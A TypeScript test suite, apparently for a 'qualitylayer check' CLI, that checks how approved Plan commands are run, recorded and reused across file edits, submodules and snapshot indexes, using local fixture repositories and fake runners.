// `qualitylayer check`: the CLI runs only the commands the approved Plan names, records each
// exit code at the build's revision, and writes one line per command into the Checks record.

import { describe, expect, test } from "bun:test"
import { copyFile, mkdir, readFile, rm, symlink } from "node:fs/promises"
import { join } from "node:path"
import { readCheckProgress } from "../../src/core/check-progress.ts"
import { materializeChecksRecord } from "../../src/core/check-receipts.ts"
import {
  allChecksPassed,
  type CommandRunner,
  checksGap,
  checksRanSinceAsked,
  checksReadyForReview,
  noteChecksAsked,
  readCheckRecords,
  runCheck,
  shellRunner,
  verifiedTasks,
} from "../../src/core/checks.ts"
import { commandsOf } from "../../src/core/docs/commands.ts"
import { readBaseline, rebaseCommands, writeBaseline } from "../../src/core/gate/baseline.ts"
import { recordSliceCommit } from "../../src/core/git/build-start.ts"
import { recordEdits } from "../../src/core/git/session-edits.ts"
import { patchReadme } from "../../src/core/task/store.ts"
import { realCtx } from "../../src/ctx.ts"
import { parseCards } from "../helpers/cardFiles.ts"
import { checkKey } from "../helpers/check-key.ts"
import { TASK_CARDS, TASK_PLAN, TASK_PLAN_AGENTS } from "../helpers/taskDocs.ts"
import { type TmpRepo, tmpRepo } from "../helpers/tmpRepo.ts"
import { verifyFixture } from "../helpers/verifyFixture.ts"

/** A runner that records what it was asked to run and answers with the given exit codes. */
function fakeRunner(exits: Record<string, number | null> = {}) {
  const ran: string[] = []
  const runner: CommandRunner = async (command) => {
    ran.push(command)
    const exit = command in exits ? (exits[command] ?? null) : 0
    return { exit, ms: 1200, output: `ran ${command}\n` }
  }
  return { ran, runner }
}

/** Real input/runner boundary, with all documents, runtime and HOME in the disposable fixture. */
async function realCheckFixture(repo: TmpRepo, command: string) {
  const f = await verifyFixture(TASK_CARDS.replaceAll("bun test", command), {
    checks: false,
    command,
  })
  const ctx = realCtx({ env: repo.env, cwd: repo.repo })
  const task = {
    ...f.task,
    repoRoot: repo.repo,
    dir: join(repo.repo, "docs/plans/input-proof"),
    runtimeDir: join(repo.home, ".qualitylayer/input-proof"),
  }
  for (const [path, content] of f.fs.files) {
    const target = path.startsWith(`${f.task.dir}/`)
      ? join(task.dir, path.slice(f.task.dir.length + 1))
      : path.startsWith(`${f.task.runtimeDir}/`)
        ? join(task.runtimeDir, path.slice(f.task.runtimeDir.length + 1))
        : null
    if (target === null) continue
    await mkdir(join(target, ".."), { recursive: true })
    await ctx.fs.writeFile(target, content)
  }
  let calls = 0
  const runner: CommandRunner = async (cmd, cwd, timeout, stream) => {
    calls++
    return shellRunner(cmd, cwd, timeout, {
      output: stream?.output ?? (async () => {}),
      env: repo.env,
    })
  }
  return { ctx, task, runner, calls: () => calls }
}

describe("complete input objects", () => {
  test("a real regular-to-link replacement reruns the now-failing approved command", async () => {
    const repo = await tmpRepo()
    try {
      const f = await realCheckFixture(repo, "test ! -L tool.txt")
      await f.ctx.fs.writeFile(join(repo.repo, "tool.txt"), "identical bytes")
      await f.ctx.fs.writeFile(join(repo.root, "target.txt"), "identical bytes")
      await repo.git(["add", "tool.txt"])
      await repo.git(["commit", "-qm", "regular command input"])
      const regular = await checkKey(f.ctx, f.task, "test ! -L tool.txt")
      expect(regular).toBeString()
      expect((await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)).ok).toBe(true)
      expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
      await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(f.calls()).toBe(1)
      await rm(join(repo.repo, "tool.txt"))
      await symlink(join(repo.root, "target.txt"), join(repo.repo, "tool.txt"))
      expect(await checkKey(f.ctx, f.task, "test ! -L tool.txt")).not.toBe(regular)
      expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
      const changed = await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(changed.ok && changed.data.passed).toBe(false)
      expect(changed.ok && changed.data.results[0]?.exit).toBe(1)
      expect(changed.ok && changed.data.results[0]?.reused).toBeUndefined()
      expect(f.calls()).toBe(2)
      expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    } finally {
      repo.cleanup()
    }
  })

  test("initialized local submodules qualify and bind dirty, untracked and current revision inputs", async () => {
    const repo = await tmpRepo()
    const source = await tmpRepo()
    try {
      await source.git(["commit", "--allow-empty", "-qm", "second child revision"])
      const newer = await source.git(["rev-parse", "HEAD"])
      const older = await source.git(["rev-parse", "HEAD~1"])
      await repo.git([
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "add",
        source.repo,
        "modules/lib",
      ])
      await repo.git(["commit", "-qam", "module input"])
      const module = join(repo.repo, "modules/lib")
      const f = await realCheckFixture(repo, "test -f modules/lib/src/main.ts")
      const key = await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")
      expect(key).toBeString()
      await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
      await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(f.calls()).toBe(1)
      await f.ctx.fs.writeFile(join(module, "src/main.ts"), "dirty tracked input")
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")).not.toBe(key)
      expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
      await repo.git(["checkout", "--", "src/main.ts"], module)
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")).toBe(key)
      await f.ctx.fs.writeFile(join(module, "untracked.txt"), "new module input")
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")).not.toBe(key)
      await rm(join(module, "untracked.txt"))
      await repo.git(["checkout", "--detach", older], module)
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")).not.toBe(key)
      await repo.git(["checkout", "--detach", newer], module)
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/src/main.ts")).toBe(key)
      // Change an input first to force an actual mid-run probe rather than unchanged reuse.
      await f.ctx.fs.writeFile(join(module, "src/main.ts"), "before command")
      const during = await runCheck(f.ctx, f.task, { kind: "all" }, async () => {
        await f.ctx.fs.writeFile(join(module, "src/main.ts"), "after command")
        return { exit: 0, ms: 1, output: "" }
      })
      const changed = during.ok ? (during.data.message ?? "") : ""
      expect(changed).toContain("runs the command again instead of reusing it")
      expect(changed).not.toContain("carry no proof")
      expect((await readCheckRecords(f.ctx, f.task)).at(-1)?.key).toBeUndefined()
      expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
      await repo.git(["submodule", "deinit", "-f", "--", "modules/lib"])
      const unavailable = await runCheck(f.ctx, f.task, { kind: "all" }, fakeRunner().runner)
      expect(unavailable.ok && unavailable.data.message).toContain("is uninitialized")
      expect((await readCheckRecords(f.ctx, f.task)).at(-1)?.key).toBeUndefined()
      expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    } finally {
      repo.cleanup()
      source.cleanup()
    }
  })

  test("nested modules use child namespaces while parent snapshot routing and index stay intact", async () => {
    const repo = await tmpRepo()
    const source = await tmpRepo()
    const nestedSource = await tmpRepo()
    try {
      await source.git([
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "add",
        nestedSource.repo,
        "nested",
      ])
      await source.git(["commit", "-qam", "nested input"])
      await repo.git([
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "add",
        source.repo,
        "modules/lib",
      ])
      await repo.git([
        "-c",
        "protocol.file.allow=always",
        "submodule",
        "update",
        "--init",
        "--recursive",
      ])
      await repo.git(["commit", "-qam", "recursive input"])
      const f = await realCheckFixture(repo, "test -f modules/lib/nested/src/main.ts")
      const original = await checkKey(f.ctx, f.task, "test -f modules/lib/nested/src/main.ts")
      expect(original).toBeString()
      const index = join(repo.repo, ".git/index")
      const beforeIndex = await readFile(index)
      const alternate = join(repo.root, "snapshot-index")
      await copyFile(index, alternate)
      const snapshot = join(repo.root, "snapshot")
      await mkdir(join(snapshot, "src"), { recursive: true })
      await mkdir(join(snapshot, "scripts"), { recursive: true })
      for (const path of ["README.md", ".gitmodules", "src/main.ts", "scripts/build.ts"])
        await copyFile(join(repo.repo, path), join(snapshot, path))
      await repo.git([
        "-c",
        "protocol.file.allow=always",
        "clone",
        "--quiet",
        source.repo,
        join(snapshot, "modules/lib"),
      ])
      await repo.git(
        ["-c", "protocol.file.allow=always", "submodule", "update", "--init", "--recursive"],
        join(snapshot, "modules/lib"),
      )
      const snapshotCtx = realCtx({
        env: {
          ...repo.env,
          GIT_DIR: join(repo.repo, ".git"),
          GIT_WORK_TREE: snapshot,
          GIT_INDEX_FILE: alternate,
        },
        cwd: snapshot,
      })
      const snapshotTask = { ...f.task, repoRoot: snapshot }
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).toBe(original)
      await snapshotCtx.fs.writeFile(join(snapshot, "src/main.ts"), "snapshot-only parent bytes")
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).not.toBe(original)
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/nested/src/main.ts")).toBe(original)
      await copyFile(join(repo.repo, "src/main.ts"), join(snapshot, "src/main.ts"))
      await snapshotCtx.fs.writeFile(
        join(snapshot, "modules/lib/src/main.ts"),
        "snapshot-only module bytes",
      )
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).not.toBe(original)
      expect(await checkKey(f.ctx, f.task, "test -f modules/lib/nested/src/main.ts")).toBe(original)
      await repo.git(["checkout", "--", "src/main.ts"], join(snapshot, "modules/lib"))
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).toBe(original)
      // Only the routed index removes README; the parent index and checkout remain untouched.
      expect(
        (await snapshotCtx.git.run(snapshot, ["update-index", "--force-remove", "README.md"])).code,
      ).toBe(0)
      await rm(join(snapshot, "README.md"))
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).not.toBe(original)
      await copyFile(index, alternate)
      await copyFile(join(repo.repo, "README.md"), join(snapshot, "README.md"))
      expect(
        await checkKey(snapshotCtx, snapshotTask, "test -f modules/lib/nested/src/main.ts"),
      ).toBe(original)
      const routed = realCtx({
        env: {
          ...repo.env,
          GIT_DIR: join(repo.repo, ".git"),
          GIT_WORK_TREE: repo.repo,
          GIT_INDEX_FILE: alternate,
        },
        cwd: repo.repo,
      })
      expect(await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts")).toBe(
        original,
      )
      const nested = join(repo.repo, "modules/lib/nested")
      await f.ctx.fs.writeFile(join(nested, "src/main.ts"), "nested dirty bytes")
      expect(await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts")).not.toBe(
        original,
      )
      await repo.git(["checkout", "--", "src/main.ts"], nested)
      expect(await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts")).toBe(
        original,
      )
      await f.ctx.fs.writeFile(join(nested, "new.txt"), "nested untracked")
      expect(await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts")).not.toBe(
        original,
      )
      await rm(join(nested, "new.txt"))
      await repo.git(
        [
          "-c",
          "user.name=Fixture",
          "-c",
          "user.email=fixture@example.invalid",
          "commit",
          "--allow-empty",
          "-qm",
          "nested revision",
        ],
        nested,
      )
      expect(await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts")).not.toBe(
        original,
      )
      expect(await readFile(index)).toEqual(beforeIndex)
      expect(await readFile(alternate)).toEqual(beforeIndex)
      const unavailable: string[] = []
      await repo.git(["submodule", "deinit", "-f", "--", "nested"], join(repo.repo, "modules/lib"))
      expect(
        await checkKey(routed, f.task, "test -f modules/lib/nested/src/main.ts", Bun.version, (s) =>
          unavailable.push(s),
        ),
      ).toBeNull()
      expect(unavailable.join(" ")).toContain("is uninitialized")
    } finally {
      repo.cleanup()
      source.cleanup()
      nestedSource.cleanup()
    }
  })
})

describe("the approved commands", () => {
  test("the approval snapshots each slice's automated validation, each card's verify line, the project checks and the Done means steps' commands", () => {
    // The steps that prove the Plan are its Done means rows now (they were the cards' scenarios).
    const withCommand = TASK_PLAN.replace(
      "| A1 | Run the built binary with `--version` | it prints exactly the version in package.json and exits 0 |",
      "| A1 | `app --version` | exit 0 |",
    )
    expect(commandsOf(`${withCommand}\n\n${TASK_PLAN_AGENTS}`, parseCards(TASK_CARDS))).toEqual({
      slices: { "1": ["bun test"], "2": ["bun test"] },
      tasks: {
        T1: ["bun test tests/version.test.ts"],
        T2: ["bun test tests/cli.test.ts"],
        T3: ["bun test tests/cli.test.ts"],
      },
      all: ["bun test"],
      proof: { A1: ["app --version"], A2: [] },
    })
  })
})

describe("runCheck", () => {
  test("registered task commits never let a passing command reuse proof after an unstaged owned edit", async () => {
    const repo = await tmpRepo()
    try {
      const base = await repo.git(["rev-parse", "HEAD"])
      await Bun.write(join(repo.repo, "owned.txt"), "first\n")
      await repo.git(["add", "owned.txt"])
      await repo.git(["commit", "-qm", "owned implementation"])
      const commit = await repo.git(["rev-parse", "HEAD"])
      const command =
        "bun -e \"process.exit(require('fs').readFileSync('owned.txt','utf8').includes('first')?0:1)\""
      const f = await realCheckFixture(repo, command)
      await patchReadme(f.ctx, f.task, { base })
      await recordSliceCommit(f.ctx, f.task, commit)
      const first = await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(first.ok && first.data.results[0]?.exit).toBe(0)
      const key = await checkKey(f.ctx, f.task, command, Bun.version)
      await Bun.write(join(repo.repo, "owned.txt"), "second\n")
      expect(await checkKey(f.ctx, f.task, command, Bun.version)).not.toBe(key)
      const changed = await runCheck(f.ctx, f.task, { kind: "all" }, f.runner)
      expect(changed.ok && changed.data.results[0]?.reused).toBeUndefined()
      expect(changed.ok && changed.data.results[0]?.exit).toBe(1)
      expect(f.calls()).toBe(2)
    } finally {
      repo.cleanup()
    }
  })
  test("a project that does not use Bun is proven without Bun; one that does is not", async () => {
    const repo = await tmpRepo()
    try {
      const folders = (repo.env.PATH ?? "").split(process.platform === "win32" ? ";" : ":")
      const noBun = folders
        .filter((folder) => Bun.which("bun", { PATH: folder }) === null)
        .join(process.platform === "win32" ? ";" : ":")
      const ctx = realCtx({ env: { ...repo.env, PATH: noBun }, cwd: repo.repo })
      const f = await verifyFixture()
      const task = { ...f.task, repoRoot: repo.repo }
      await ctx.fs.writeFile(
        join(repo.repo, "wordcount.py"),
        "def count(t):\n    return len(t.split())\n",
      )
      const said: string[] = []
      const python = await checkKey(ctx, task, "python3 -m unittest", undefined, (s) =>
        said.push(s),
      )
      expect(python).toBeString()
      expect(said).toEqual([])
      // A passing result is reused, as it is for a project with Bun.
      expect(await checkKey(ctx, task, "python3 -m unittest")).toBe(python)
      expect(await checkKey(ctx, task, "python3 -m pytest")).not.toBe(python)
      // A command that runs Bun, or a Bun project, says plainly what is missing.
      expect(await checkKey(ctx, task, "bun test", undefined, (s) => said.push(s))).toBeNull()
      expect(said.join(" ")).toContain("no `bun` is on the PATH")
      expect(said.join(" ")).not.toContain("restore")
      await ctx.fs.writeFile(join(repo.repo, "bun.lock"), "{}")
      said.length = 0
      expect(await checkKey(ctx, task, "npm test", undefined, (s) => said.push(s))).toBeNull()
      expect(said).toHaveLength(1)
    } finally {
      repo.cleanup()
    }
  })
  test("an unchanged passing command is reused without calling the runner", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner, ran } = fakeRunner()
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    const again = await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(ran).toEqual(["bun test"])
    expect(again.ok && again.data.results[0]?.reused).toBe(true)
    expect((await readCheckRecords(f.ctx, f.task)).at(-1)).toMatchObject({
      reused: true,
      ran: true,
      exit: 0,
    })
  })
  test("an uncommitted edit to a planned file prevents reuse, including edits during the run", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner, ran } = fakeRunner()
    const planned = join(f.repoRoot, "src/main.ts")
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    await f.ctx.fs.writeFile(planned, "first")
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    await f.ctx.fs.writeFile(planned, "second")
    const during = await runCheck(f.ctx, f.task, { kind: "all" }, async (...args) => {
      await f.ctx.fs.writeFile(planned, "changed while running")
      return runner(...args)
    })
    expect((await readCheckRecords(f.ctx, f.task)).at(-1)?.key).toBeUndefined()
    // The reply says what that means and what to do, without reading like a failure.
    const said = during.ok ? String(during.data.message) : ""
    expect(said).toContain("One of this task's files was saved while the check ran.")
    expect(said).toContain("Nothing to fix")
    expect(said).not.toContain("without a key")
    expect(said).not.toContain("not fresh proof")
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(ran).toHaveLength(4)
  })
  // 10 Nov 2026: a card's check failed only because a file was saved while the test runner captured
  // the tree, and stayed failed on the card: nothing ran it again.
  test("a check that failed while its files were saved is run once more, and that run is the result", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const planned = join(f.repoRoot, "src/main.ts")
    let calls = 0
    const made = await runCheck(f.ctx, f.task, { kind: "all" }, async () => {
      calls++
      // The first run is cut short by a save; the second finds the files still.
      if (calls === 1) await f.ctx.fs.writeFile(planned, "saved during the first run")
      return { exit: calls === 1 ? 1 : 0, ms: 5, output: `run ${calls}\n` }
    })
    expect(calls).toBe(2)
    expect(made.ok && made.data.passed).toBe(true)
    const records = await readCheckRecords(f.ctx, f.task)
    // One record, the second run's: a pass with its key, never the first run's failure.
    expect(records.map((r) => [r.scope, r.exit, r.notRun])).toEqual([["all", 0, undefined]])
    expect(records[0]?.key).toBeString()
    const message = made.ok ? String(made.data.message) : ""
    expect(message).toContain("`bun test` was run again")
    expect(message).not.toContain("A project check is red")
    expect(await f.ctx.fs.readFile(records[0]?.log ?? "")).toContain("run 1\n")
    expect(await f.ctx.fs.readFile(records[0]?.log ?? "")).toContain("run 2\n")
  })
  test("a check whose files keep being saved under it is recorded as not established, not as failed", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const planned = join(f.repoRoot, "src/main.ts")
    let calls = 0
    const made = await runCheck(f.ctx, f.task, { kind: "all" }, async () => {
      calls++
      await f.ctx.fs.writeFile(planned, `saved during run ${calls}`)
      return { exit: 1, ms: 5, output: `run ${calls}\n` }
    })
    // Run again once, never in a loop.
    expect(calls).toBe(2)
    expect(made.ok && made.data.passed).toBe(false)
    expect(made.ok && made.data.results[0]).toMatchObject({ exit: null, passed: false })
    const [record] = await readCheckRecords(f.ctx, f.task)
    expect(record?.exit).toBeNull()
    expect(record?.key).toBeUndefined()
    expect(record?.notRun).toContain("saved while it ran, on both runs")
    expect(record?.notRun).toContain("exit 1")
    const message = made.ok ? String(made.data.message) : ""
    expect(message).toContain("`bun test`: no result is established")
    expect(message).toContain("Run the check again")
    // It is not called red, and nothing asks for a fix.
    expect(message).not.toContain("A project check is red")
    expect(message).not.toContain("Nothing to fix")
  })
  test("a failure with its files left alone runs once and stands", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner, ran } = fakeRunner({ "bun test": 1 })
    const made = await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(ran).toEqual(["bun test"])
    expect(made.ok && made.data.passed).toBe(false)
    expect((await readCheckRecords(f.ctx, f.task)).map((r) => r.exit)).toEqual([1])
  })
  test("a file outside the build's paths neither voids the run nor expires its proof", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner, ran } = fakeRunner()
    await f.addNewFile("other/new.ts", "first")
    await runCheck(f.ctx, f.task, { kind: "all" }, async (...args) => {
      await f.ctx.fs.writeFile(join(f.repoRoot, "other/new.ts"), "another session saved it")
      return runner(...args)
    })
    const [record] = await readCheckRecords(f.ctx, f.task)
    expect(record?.key).toBeString()
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
    await f.ctx.fs.writeFile(join(f.repoRoot, "other/new.ts"), "saved again")
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(ran).toEqual(["bun test"])
    // A planned file is the build's own: editing it expires the proof, and the reply names it.
    f.changeCode()
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    expect(await checksGap(f.ctx, f.task)).toBe(
      "the source changed after `bun test` last ran (changed: src/main.ts).",
    )
  })
  test("changing a lockfile or command invalidates reuse", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner, ran } = fakeRunner()
    await f.ctx.fs.writeFile(join(f.repoRoot, "bun.lock"), "one")
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    await f.ctx.fs.writeFile(join(f.repoRoot, "bun.lock"), "two")
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    const details = join(f.task.dir, "agents/01-plan.md")
    await f.ctx.fs.writeFile(
      details,
      (await f.ctx.fs.readFile(details)).replace(
        "**Project checks:** `bun test`",
        "**Project checks:** `bun test tests/new.test.ts`",
      ),
    )
    await rebaseCommands(f.ctx, f.task)
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(ran).toEqual(["bun test", "bun test", "bun test tests/new.test.ts"])
  })
  test("an explicit long-check budget reaches the runner without changing approved commands", async () => {
    const f = await verifyFixture(undefined, {
      checks: false,
      env: { QUALITYLAYER_CHECK_TIMEOUT_MS: "1800000" },
    })
    const seen: number[] = []
    const reply = await runCheck(
      f.ctx,
      f.task,
      { kind: "all" },
      async (_command, _cwd, timeout) => {
        seen.push(timeout)
        return { exit: 0, output: "", ms: 1 }
      },
    )
    expect(reply.ok).toBe(true)
    expect(seen).toEqual([1800000])
  })

  test("check all runs the project checks and records them at the build's revision", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { ran, runner } = fakeRunner()
    const reply = await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(reply.ok).toBe(true)
    if (!reply.ok) return
    expect(ran).toEqual(["bun test"])
    expect(reply.data).toMatchObject({ scope: "all", passed: true })
    expect(reply.data.results[0]).toMatchObject({
      command: "bun test",
      ran: true,
      exit: 0,
      secs: 1.2,
    })
    const records = await readCheckRecords(f.ctx, f.task)
    expect(records.map((r) => [r.scope, r.command, r.exit, r.ran])).toEqual([
      ["all", "bun test", 0, true],
    ])
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
    // One line in the Checks record; the full output in the runtime folder.
    const log = await f.ctx.fs.readFile(join(f.task.dir, "records/checks.md"))
    expect(log).toMatch(
      /# Checks\n\n- all · working tree \((?:base \S+|no commit)\) · `bun test` · exit 0 · 1\.2s/,
    )
    expect(await f.ctx.fs.readFile(String(reply.data.results[0]?.log))).toBe("ran bun test\n")
  })

  test("saving Notes during a check keeps the original bytes and the exact receipt", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const notes = join(f.task.dir, "agents/02-implement.md")
    const legacy = "- all · 0234567 · `bun test` · exit 1 · 3.5s\r\n"
    const original = (await f.ctx.fs.readFile(notes)).replace(
      "## Notes",
      `## Checks\n\n${legacy}\n## Notes`,
    )
    const saved = original.replace("## Notes\n", "## Notes\n\nA concurrent edit.\n")
    await f.ctx.fs.writeFile(notes, original)
    const read = f.ctx.fs.readFile
    f.ctx.fs.readFile = async (path) => {
      const snapshot = await read(path)
      if (path === notes && (await readCheckRecords(f.ctx, f.task)).some((r) => r.display)) {
        await f.ctx.fs.writeFile(notes, saved)
      }
      return snapshot
    }
    const { runner } = fakeRunner()
    expect((await runCheck(f.ctx, f.task, { kind: "all" }, runner)).ok).toBe(true)
    f.ctx.fs.readFile = read
    expect(await read(notes)).toBe(saved)
    const sidecar = join(f.task.dir, "records/checks.md")
    const markdown = await read(sidecar)
    for (const line of (await readCheckRecords(f.ctx, f.task)).at(-1)?.display?.lines ?? [])
      expect(markdown).toContain(line)
    expect(markdown).toContain(legacy)
    expect(markdown).not.toContain("A concurrent edit.")
    const withLock = f.ctx.fs.withLock
    f.ctx.fs.withLock = async () => {
      throw new Error("Reading the current projection must leave watchers idle")
    }
    expect(await materializeChecksRecord(f.ctx, f.task)).toBe(markdown)
    f.ctx.fs.withLock = withLock
    await f.ctx.fs.remove(sidecar)
    await materializeChecksRecord(f.ctx, f.task)
    expect(await read(sidecar)).toBe(markdown)
    expect(await read(notes)).toBe(saved)
  })

  test("a red command is recorded as red, and the judge waits", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner } = fakeRunner({ "bun test": 1 })
    const reply = await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(reply.ok && reply.data.passed).toBe(false)
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
  })

  test("a run that ended but could not be recorded keeps its real exit, time and log", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const runner: CommandRunner = async () => ({
      exit: 1,
      ms: 180_000,
      output: "step 5 failed\n",
      get isolated(): string[] {
        throw new Error("the record could not be written")
      },
    })
    const result = await runCheck(f.ctx, f.task, { kind: "all" }, runner, "ended-unrecorded")
    if (!result.ok) throw new Error(result.error.message)
    const ran = result.data.results[0]
    expect(ran).toMatchObject({ ran: true, exit: 1, secs: 180, passed: false })
    expect(ran?.log).toEqual(expect.stringContaining("ended-unrecorded-1.log"))
    expect(ran?.notRun).toContain("the record could not be written")
    expect(ran?.notRun).not.toBe("worker stopped")
    expect((await readCheckRecords(f.ctx, f.task)).at(-1)).toMatchObject({
      check: "ended-unrecorded",
      exit: 1,
      ms: 180_000,
      log: expect.stringContaining("ended-unrecorded-1.log"),
    })
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
  })

  test("changed inputs need a new run before the judge, and their own settlement", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner } = fakeRunner({ "bun test": 1 })
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(await checksReadyForReview(f.ctx, f.task)).toBe(true)
    f.changeCode("+a different implementation\n")
    expect(await checksReadyForReview(f.ctx, f.task)).toBe(false)
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    expect(await checksReadyForReview(f.ctx, f.task)).toBe(true)
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    expect((await readCheckRecords(f.ctx, f.task)).map((row) => row.exit)).toEqual([1, 1, 1])
  })

  test("checks run after next asked for them stand once, so check all and next judge cannot circle", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const { runner } = fakeRunner()
    // Nothing asked yet: a run on moved inputs does not stand.
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    f.changeCode("+another session's unfinished edit\n")
    expect(await checksReadyForReview(f.ctx, f.task)).toBe(false)
    expect(await checksRanSinceAsked(f.ctx, f.task)).toBe(false)
    // next asks for check all; the agent runs it; the inputs move again before next judge.
    await noteChecksAsked(f.ctx, f.task)
    f.clock.set(f.clock.now() + 100)
    await runCheck(f.ctx, f.task, { kind: "all" }, runner)
    f.changeCode("+it moved again\n")
    expect(await checksReadyForReview(f.ctx, f.task)).toBe(false)
    expect(await checksRanSinceAsked(f.ctx, f.task)).toBe(true)
    // Asked again, the earlier runs no longer count: the next ask needs its own run.
    f.clock.set(f.clock.now() + 100)
    await noteChecksAsked(f.ctx, f.task)
    expect(await checksRanSinceAsked(f.ctx, f.task)).toBe(false)
  })

  test("a passing record proves unchanged content across HEAD movement, but not changed code", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    await runCheck(f.ctx, f.task, { kind: "all" }, fakeRunner().runner)
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
    f.moveUnrelatedHead()
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
    f.changeCode()
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    await runCheck(f.ctx, f.task, { kind: "all" }, fakeRunner().runner)
    expect(await allChecksPassed(f.ctx, f.task)).toBe(true)
  })

  test("missing input proof, changed runtime PATH, a non-run and stale command approval cannot qualify", async () => {
    const f = await verifyFixture()
    const path = join(f.task.runtimeDir, "checks.json")
    const records = await readCheckRecords(f.ctx, f.task)
    await f.ctx.fs.writeFile(
      path,
      JSON.stringify(records.map(({ key: _key, ...record }) => record)),
    )
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    await f.recordChecks()
    const oldEnv = f.ctx.env
    f.ctx.env = {
      ...oldEnv,
      get: (name) => (name === "PATH" ? "changed-runtime-path" : oldEnv.get(name)),
    }
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    f.ctx.env = oldEnv
    const runtime = f.ctx.runtime
    f.ctx.runtime = { bunVersion: async () => "changed-bun-version" }
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    f.ctx.runtime = { bunVersion: async () => null }
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    f.ctx.runtime = runtime
    const current = await readCheckRecords(f.ctx, f.task)
    await f.ctx.fs.writeFile(
      path,
      JSON.stringify([...current, { ...current.at(-1), notRun: "no tests selected" }]),
    )
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
    await f.recordChecks()
    await f.ctx.fs.remove(join(f.task.runtimeDir, "plan-baseline.json"))
    expect(await allChecksPassed(f.ctx, f.task)).toBe(false)
  })

  test("a slice's and a card's commands; a verified card shows as verified", async () => {
    const f = await verifyFixture(undefined, { checks: false })
    const slice = fakeRunner()
    expect((await runCheck(f.ctx, f.task, { kind: "slice", n: 1 }, slice.runner)).ok).toBe(true)
    expect(slice.ran).toEqual(["bun test"])
    const card = fakeRunner()
    await runCheck(f.ctx, f.task, { kind: "task", id: "T2" }, card.runner)
    expect(card.ran).toEqual(["bun test tests/cli.test.ts"])
    expect([...(await verifiedTasks(f.ctx, f.task))]).toEqual(["T2"])
    const log = await f.ctx.fs.readFile(join(f.task.dir, "records/checks.md"))
    expect(log).toContain("- slice 1 · ")
    expect(log).toContain("- T2 · ")
  })

